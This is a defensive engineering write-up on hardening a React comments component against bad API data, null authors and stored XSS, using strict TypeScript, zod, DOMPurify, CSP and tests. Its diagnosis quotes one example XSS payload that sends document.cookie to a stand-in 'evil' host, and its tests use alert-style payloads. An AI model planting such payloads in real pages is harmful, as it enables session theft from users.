# Hardening the comments data boundary and rendering

## Diagnosis

1. **`as Comment[]` is a claim, not a check.** `response.json()` returns `any`, and the cast tells the compiler to trust it. Missing fields, wrong types, or a `{error: ...}` body all reach the UI as values typed as `Comment`.
2. **`strict: false`.** This turns off `strictNullChecks`, so `author` is treated as always present and the compiler never warns about deleted users. Implicit `any` also spreads without any signal.
3. **`author!.name`.** A non-null assertion hides exactly the case that happens in production, a deleted user (`author: null`), and it crashes the whole render tree unless there's an error boundary.
4. **`dangerouslySetInnerHTML` with server content is stored XSS.** A comment containing `<img src=x onerror=fetch('//evil?'+document.cookie)>` runs in every viewer's session. "We only want bold" doesn't make it safe, because the browser renders whatever HTML it's given.

## Fixes

### 1. Turn on strictness incrementally

```jsonc
// tsconfig.json
{
  "compilerOptions": {
    "strict": true,
    "noUncheckedIndexedAccess": true,
    "exactOptionalPropertyTypes": true,
    "useUnknownInCatchVariables": true
  }
}
```

In a large codebase, turn it on and fix errors module by module, or use a second `tsconfig.strict.json` with `include` listing the files that have been migrated, run in CI. Add the `@typescript-eslint/no-non-null-assertion` and `no-unsafe-*` lint rules.

### 2. Validate at the boundary with a schema

```ts
import { z } from "zod";

const AuthorSchema = z.object({
  id: z.string(),
  name: z.string(),
  avatarUrl: z.string().url().optional(),
});

const CommentSchema = z.object({
  id: z.string(),
  body: z.string().max(10_000),        // raw markdown-ish text, NOT HTML
  createdAt: z.string().datetime(),
  author: AuthorSchema.nullable(),     // deleted users come back as null
});
export type Comment = z.infer<typeof CommentSchema>;

export async function fetchComments(signal?: AbortSignal): Promise<Comment[]> {
  const res = await fetch("/api/comments", { signal, headers: { Accept: "application/json" } });
  if (!res.ok) throw new ApiError(`GET /api/comments failed: ${res.status}`, res.status);
  const json: unknown = await res.json();
  const parsed = z.array(CommentSchema).safeParse(json);
  if (!parsed.success) {
    reportError(parsed.error);          // log shape mismatch with no PII
    throw new ApiError("Invalid comments payload", 502);
  }
  return parsed.data;
}
```

The type is derived from the schema, so the runtime check and the static type can't drift apart. If a single bad item shouldn't blank the whole list, parse item by item and drop or flag the invalid ones. Valibot or ArkType are smaller alternatives if bundle size matters. Generated types from an OpenAPI spec help too, but only a runtime validator actually checks the data at runtime.

### 3. Model absence instead of asserting it away

```tsx
function AuthorLabel({ author }: { author: Comment["author"] }) {
  if (author === null) return <span className="text-muted">Deleted user</span>;
  return <span>{author.name}</span>;
}
```

With `strictNullChecks` on, `author.name` without the guard no longer compiles.

### 4. Keep formatting without injecting HTML

**Preferred: don't render HTML at all.** Store the comment as plain text with a tiny markup subset (`**bold**`) and turn it into React elements. React escapes text children, so this can't produce XSS:

```tsx
function renderBold(text: string): React.ReactNode[] {
  return text.split(/(\*\*[^*]+\*\*)/g).map((part, i) =>
    part.startsWith("**") && part.endsWith("**") && part.length > 4
      ? <strong key={i}>{part.slice(2, -2)}</strong>
      : <React.Fragment key={i}>{part}</React.Fragment>
  );
}

export function CommentBody({ body }: { body: string }) {
  return <p className="whitespace-pre-wrap">{renderBold(body)}</p>;
}
```

If you need richer markdown, use `react-markdown` (its default doesn't render raw HTML) with `allowedElements={["strong","em","p","br"]}`.

**If the backend must keep sending HTML**, for example because of legacy data, sanitise it with an allow-list right before rendering:

```tsx
import DOMPurify from "dompurify";

const clean = DOMPurify.sanitize(comment.bodyHtml, {
  ALLOWED_TAGS: ["b", "strong", "em", "i", "br", "p"],
  ALLOWED_ATTR: [],
});
return <div dangerouslySetInnerHTML={{ __html: clean }} />;
```

Put that in one `SafeHtml` component and ban `dangerouslySetInnerHTML` elsewhere with `react/no-danger` in ESLint. Sanitise on the server at write time as well, as defence in depth. The client still sanitises because it's the last line.

**Defence in depth:** add a Content-Security-Policy (`script-src 'self'; object-src 'none'; base-uri 'none'`, ideally with nonces), and consider Trusted Types (`require-trusted-types-for 'script'`) so any stray `innerHTML` sink fails loudly.

## Verification

- **Type-level:** `tsc --noEmit` passes under `strict: true`. A test file with `// @ts-expect-error` on `comment.author.name` without a guard shows the compiler now enforces the null case.
- **Boundary unit tests** (Vitest):
  ```ts
  it("rejects malformed payload", async () => {
    mockFetch({ comments: "nope" });
    await expect(fetchComments()).rejects.toThrow("Invalid comments payload");
  });
  it("accepts deleted author", async () => {
    mockFetch([{ id: "1", body: "hi", createdAt: "2026-01-01T00:00:00Z", author: null }]);
    expect((await fetchComments())[0].author).toBeNull();
  });
  ```
- **Rendering tests** (React Testing Library):
  ```ts
  it("renders bold but not script", () => {
    const { container } = render(<CommentBody body={'**hi** <img src=x onerror="alert(1)">'} />);
    expect(container.querySelector("strong")?.textContent).toBe("hi");
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("<img");
  });
  it("shows 'Deleted user' instead of crashing", () => {
    render(<CommentItem comment={{ ...base, author: null }} />);
    expect(screen.getByText("Deleted user")).toBeInTheDocument();
  });
  ```
  Run a list of standard XSS payloads (`<svg onload>`, `javascript:` links, `<iframe srcdoc>`) through the renderer, or through `SafeHtml` if you went the sanitising route.
- **E2E (Playwright):** seed a malicious comment, load the dashboard, and assert that no `dialog` event fires and there are no CSP violation reports.
- Add an error boundary around the comment list so any future rendering bug degrades to a message, not a blank page.

## Trade-offs and uncertainty

- Moving from HTML to markup needs a data migration. Convert existing `<b>` to `**` on the server, or keep the DOMPurify path for legacy rows. I've assumed bold (plus maybe italics) is the whole formatting requirement.
- Zod adds about 12 kB gzipped. Valibot is lighter. Validation cost is negligible for normal comment volumes.
- Failing the whole list on one bad item is safe but harsh. Per-item validation is friendlier.
- `strict: true` may surface many errors. Budget time for it, or migrate per directory.
